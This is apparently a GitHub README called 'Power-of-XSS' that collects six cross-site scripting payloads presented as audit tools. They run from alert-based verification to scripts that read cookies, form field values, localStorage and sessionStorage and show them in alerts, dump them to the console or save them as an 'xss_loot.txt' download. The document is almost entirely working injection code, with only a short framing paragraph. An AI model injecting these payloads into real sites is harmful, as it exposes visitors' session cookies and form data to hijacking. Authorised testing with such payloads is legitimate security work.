<img width="3780" height="1890" alt="XSS" src="https://github.com/user-attachments/assets/821da5de-e330-4fbb-9eb9-2100bc4c21da" />

# Power-of-XSS

These payloads serve as Cross Site Scripting (XSS) tools for verifying injection vulnerabilities and extracting session related data during security audits. They automate tasks like cookie exfiltration, DOM manipulation, and data logging to demonstrate the impact of unauthorized script execution.

# 1. Simple Verification
```bash
<script>alert('XSS')</script>
```
```bash
<script>alert(document.domain)</script>
```
# 2. Cookie Extraction
```bash
<script>alert('🍪 COOKIES: '+document.cookie)</script>
```
# 3. Reveal Hidden Elements & Debug
```bash
<script>
document.querySelectorAll('*').forEach(el => {
    let s = getComputedStyle(el);
    if (s.display === 'none' || s.visibility === 'hidden') {
        el.style.cssText = 'display:block!important;visibility:visible!important;background:yellow!important;border:2px solid red!important;position:relative;z-index:99999;';
    }
});
alert(document.querySelectorAll('[style*="display:none"],[style*="visibility:hidden"],.hidden').length + ' HIDDEN ELEMENTS REVEALED!');
</script>
```
# 4. Browser Console Dump (Basic)
```bash
<script>
console.clear();
console.log('%c🔥 PENTEST LOOT', 'font-size:20px');
console.log('Domain:', location.host);
console.log('Cookies:', document.cookie);
console.table(Array.from(document.querySelectorAll('input[name],textarea[name]')).map(i => ({
    name: i.name || i.id,
    value: i.value,
    type: i.type
})));
console.log('Storage:', {
    localStorage,
    sessionStorage
});
alert('📊 FULL DUMP IN CONSOLE (F12)');
</script>
```
# 5. DATA:URI DOWNLOAD (Saves cookies as file!)
```bash
<script>let data='data:text/plain,PENTEST%20LOOT%0ADomain%3A'+location.host+'%0ACookies%3A'+document.cookie+'%0AForms%3A'+document.forms.length;let a=document.createElement('a');a.href=data;a.download='xss_loot.txt';a.click();alert('💾 COOKIES DOWNLOADED AS FILE!')</script>
```
# 6. Full Disclosure Alert (Comprehensive)
```bash
<script>
alert("🔥 PENTEST FULL DISCLOSURE 🔥\n\nDOMAIN: " + location.host + "\nPATH: " + location.pathname + "\nCOOKIES:\n" + document.cookie + "\n\nFORMS: " + document.forms.length + "\nPASSWORDS: " + document.querySelectorAll('input[type=password]').length + "\nHIDDEN: " + document.querySelectorAll('input[type=hidden]').length + "\n\nSTORAGE:\n" + Object.keys(localStorage).join('\n') + "\n" + Object.keys(sessionStorage).join('\n') + "\n\nFORM DATA:\n" + Array.from(document.querySelectorAll('input[name],textarea[name]')).slice(0, 20).map(function(i) {
    return i.name + ": '" + i.value.substring(0, 40) + "'"
}).join("\n"))
</script>
```
